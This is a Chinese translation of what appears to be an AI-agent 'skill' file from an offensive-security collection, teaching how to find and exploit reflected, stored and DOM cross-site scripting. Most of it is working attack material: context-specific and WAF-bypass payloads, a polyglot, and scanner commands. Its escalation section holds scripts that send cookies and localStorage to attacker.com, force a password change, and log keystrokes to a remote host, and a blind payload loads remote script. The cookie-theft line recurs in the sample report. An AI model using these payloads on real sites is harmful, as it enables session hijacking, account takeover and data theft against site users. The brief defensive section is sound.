---
name: xss-reflected-stored-dom
title: XSS 检测与利用
description: 检测并利用跨站脚本（XSS）漏洞，包括反射型、存储型与 DOM 型变体。在测试 Web 应用的 JavaScript 注入、HTML 注入、输入净化绕过或内容安全策略绕过时使用本技能。涵盖 WAF 绕过 Payload、变异型 XSS、带外回调的盲打 XSS，以及用于会话劫持与账户接管的利用链。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [xss, cross-site-scripting, reflected-xss, stored-xss, dom-xss, waf-bypass, javascript-injection, bug-bounty]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/xss-reflected-stored-dom/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# XSS 检测与利用

## 使用场景
- 在测试 Web 应用中用户输入所引发的 JavaScript 注入时
- 在漏洞赏金狩猎中，当你在页面源码里看到被反射的参数时
- 在测试富文本编辑器、评论系统或个人资料字段是否存在存储型 XSS 时
- 当 JavaScript 动态处理 URL 片段或 `document.location` 时
- 当你需要把 XSS 与其他漏洞串联以实现账户接管时
- 在测试内容安全策略（CSP）是否存在绕过机会时

**不应使用的场景**：如果应用没有面向用户的 HTML 输出（纯 API 后端）—— 请改用 API 安全类技能。

## 前置条件
- 已配置浏览器代理的 Burp Suite
- 用于自动化 XSS 扫描的 `dalfox` 或 `XSStrike`
- 一个盲打 XSS 回调服务器（`bxss.me`、`xsshunter.com` 或自建）
- 用于 DOM 分析的浏览器 DevTools
- 目标必须在 HTML/JS 输出中的某处渲染用户输入

## 工作流程

### 阶段 1：识别注入点

```bash
# 测绘所有会在响应中反射的用户可控输入
# 检查：URL 参数、表单字段、头部（Referer、User-Agent）、Cookie

# 快速反射测试 —— 注入一个唯一字符串并搜索它
CANARY="cybsk1337xss"

# 测试 URL 参数
curl -s "https://target.com/search?q=${CANARY}" | grep -i "$CANARY"

# 用特殊字符测试以检查编码情况
curl -s "https://target.com/search?q=<script>alert(1)</script>" | grep -i "script"

# 使用 gxss 进行自动化反射检测
echo "https://target.com/search?q=test" | gxss -p cybsk1337

# 使用 kxss 查找特殊字符未被编码的反射
echo "https://target.com" | hakrawler | kxss
```

### 阶段 2：上下文分析 —— 输入落在哪里？

绕过技术完全取决于你的输入被反射到**哪里**：

```
上下文 1：位于 HTML 标签之间
  <div>YOUR_INPUT_HERE</div>
  → Payload: <script>alert(1)</script>
  → Payload: <img src=x onerror=alert(1)>

上下文 2：位于 HTML 属性内部
  <input value="YOUR_INPUT_HERE">
  → Payload: " onmouseover="alert(1)
  → Payload: "><script>alert(1)</script>

上下文 3：位于 JavaScript 内部
  var x = "YOUR_INPUT_HERE";
  → Payload: ";alert(1)//
  → Payload: '-alert(1)-'

上下文 4：位于 URL/href 内部
  <a href="YOUR_INPUT_HERE">
  → Payload: javascript:alert(1)
  → Payload: data:text/html,<script>alert(1)</script>

上下文 5：位于 CSS 内部
  style="color: YOUR_INPUT_HERE"
  → Payload: red;background:url(javascript:alert(1))

上下文 6：位于注释内部
  <!-- YOUR_INPUT_HERE -->
  → Payload: --><script>alert(1)</script><!--
```

### 阶段 3：反射型 XSS 利用

```bash
# 基础 Payload —— 按复杂度递增的顺序测试
# 级别 1：无过滤
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

# 级别 2：script 标签被拦截
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>

# 级别 3：事件处理器被拦截
<a href="javascript:alert(1)">click</a>
<iframe src="javascript:alert(1)">
<embed src="data:text/html,<script>alert(1)</script>">

# 级别 4：WAF 绕过 Payload
<svg/onload=alert`1`>
<img src=x onerror=alert&lpar;1&rpar;>
<script>alert(String.fromCharCode(88,83,83))</script>
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<svg><script>al\u0065rt(1)</script>
<%00script>alert(1)</script>
<scr<script>ipt>alert(1)</scr</script>ipt>

# 使用 dalfox 进行自动化扫描
dalfox url "https://target.com/search?q=test" \
  --blind "https://your-bxss-server.com" \
  --waf-evasion \
  -o xss_results.json

# 使用 XSStrike 进行进阶检测
python3 xsstrike.py -u "https://target.com/search?q=test" --fuzzer
```

### 阶段 4：存储型 XSS 测试

```bash
# 测试每一个会被存储并展示给其他用户的输入：
# - 个人资料字段（姓名、简介、关于）
# - 评论 / 评价
# - 文件上传名称
# - 支持工单
# - 论坛帖子

# 存储型 XSS Payload 示例
# 在个人资料姓名中：
<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>

# 在文件上传名称中：
"><img src=x onerror=alert(document.domain)>.png

# 盲打 XSS（当管理员查看你的输入时触发）：
"><script src=https://your-bxss-server.com/payload.js></script>

# 多语境 Payload（可在多种上下文中生效）：
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

### 阶段 5：DOM 型 XSS

```javascript
// DOM XSS 源点 —— 用户输入进入 DOM 的位置
// 检查其中是否有任何一项流向危险的汇点：

// 源点：
document.URL
document.documentURI
document.location (href, search, hash, pathname)
document.referrer
window.name
window.postMessage()
localStorage / sessionStorage

// 汇点（危险函数）：
eval()
document.write()
document.writeln()
element.innerHTML
element.outerHTML
element.insertAdjacentHTML()
$.html()  // jQuery
setTimeout(userInput)
setInterval(userInput)
new Function(userInput)
location.href = userInput
location.assign(userInput)

// 通过 URL 片段测试 DOM XSS（片段不会发送到服务器）：
https://target.com/page#<img src=x onerror=alert(1)>
https://target.com/page#javascript:alert(1)

// 在 JavaScript 源码中寻找这些模式：
// 易受攻击的模式：
document.getElementById('output').innerHTML = location.hash.slice(1);

// 使用浏览器 DevTools 查找 DOM XSS：
// 1. 打开 DevTools → Sources → Event Listener Breakpoints
// 2. 勾选 "Script > Script First Statement"
// 3. 追踪用户输入在 JavaScript 执行过程中的流转
```

### 阶段 6：影响升级

```javascript
// 超越 alert(1) —— 演示真实影响：

// 会话劫持
<script>
fetch('https://attacker.com/steal', {
  method: 'POST',
  body: JSON.stringify({
    cookies: document.cookie,
    localStorage: JSON.stringify(localStorage),
    url: window.location.href
  })
});
</script>

// 通过修改密码实现账户接管
<script>
fetch('/api/user/change-password', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({new_password: 'hacked123'})
});
</script>

// 键盘记录器
<script>
document.onkeypress = function(e) {
  fetch('https://attacker.com/log?k=' + e.key);
};
</script>

// 加密货币挖矿脚本注入（仅用于影响演示）
// 钓鱼覆盖层注入
// 通过存储型 XSS 访问管理面板
```


## 🔵 蓝队检测

- **CSP 头部**：实施严格的内容安全策略（`script-src 'self'`）
- **输出编码**：在输出时对所有用户输入进行 HTML 实体编码
- **输入校验**：在可能的情况下对允许的字符采用白名单
- **WAF 规则**：拦截常见 XSS 模式，但不要只依赖 WAF
- **Sigma 规则**：在 Web 服务器访问日志中检测 XSS Payload
- **HTTPOnly Cookie**：阻止通过 JavaScript 窃取 Cookie

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 反射型 XSS | 请求中的 Payload 被立即反射到响应中 |
| 存储型 XSS | Payload 被保存在服务端并展示给其他用户 |
| DOM 型 XSS | Payload 完全在客户端由 JavaScript 处理 |
| 盲打 XSS | 在你无法看到的上下文（管理面板）中触发的存储型 XSS |
| 变异型 XSS | 利用浏览器 HTML 解析器的变异特性绕过净化 |
| CSP 绕过 | 规避内容安全策略以执行脚本 |
| 多语境 Payload | 单个 Payload 可在多种注入上下文中生效 |

## 工具与系统
| 工具 | 用途 | 安装 |
|------|---------|---------|
| Dalfox | 快速的 XSS 扫描器，支持 WAF 绕过 | `go install github.com/hahwul/dalfox/v2@latest` |
| XSStrike | 带模糊测试器的进阶 XSS 检测工具 | `pip3 install xsstrike` |
| BXSS | 盲打 XSS 回调服务器 | `bxss.me` 或自建 |
| kxss | 查找带特殊字符的反射参数 | `go install github.com/Emoe/kxss@latest` |
| Burp Suite | 拦截、修改并重放 XSS Payload | portswigger.net |

## 输出格式
```
XSS 漏洞报告
========================
标题：用户资料简介字段中的存储型 XSS
严重程度：高（CVSS 8.1）
类型：存储型 XSS
端点：POST /api/v1/profile/update（bio 参数）
触发点：GET /user/{username}/profile（任意访客）

复现步骤：
1. 以攻击者身份登录，导航到个人资料设置
2. 将 bio 字段设置为：<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>
3. 保存个人资料
4. 当任何用户访问攻击者的个人资料页面时，其 Cookie 会被窃取

影响：
- 任何查看该资料页的用户都会被会话劫持
- 通过 Cookie 窃取实现账户接管
- 可大规模利用（在公开资料页上可见）
- 可通过盲打 XSS 升级为管理员账户接管

修复建议：
- 对所有用户生成内容实施输出编码（HTML 实体编码）
- 部署内容安全策略：script-src 'self'
- 将会话 Cookie 标记为 HttpOnly 与 Secure
- 使用 DOMPurify 库进行客户端 HTML 净化
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[XSS 防御速查表](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Scripting_Prevention_Cheat_Sheet.html)
- PortSwigger：[XSS 实验环境](https://portswigger.net/web-security/cross-site-scripting)
- MITRE ATT&CK：[T1059.007 — JavaScript](https://attack.mitre.org/techniques/T1059/007/)
- PayloadsAllTheThings：[XSS Payload](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/xss-reflected-stored-dom/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
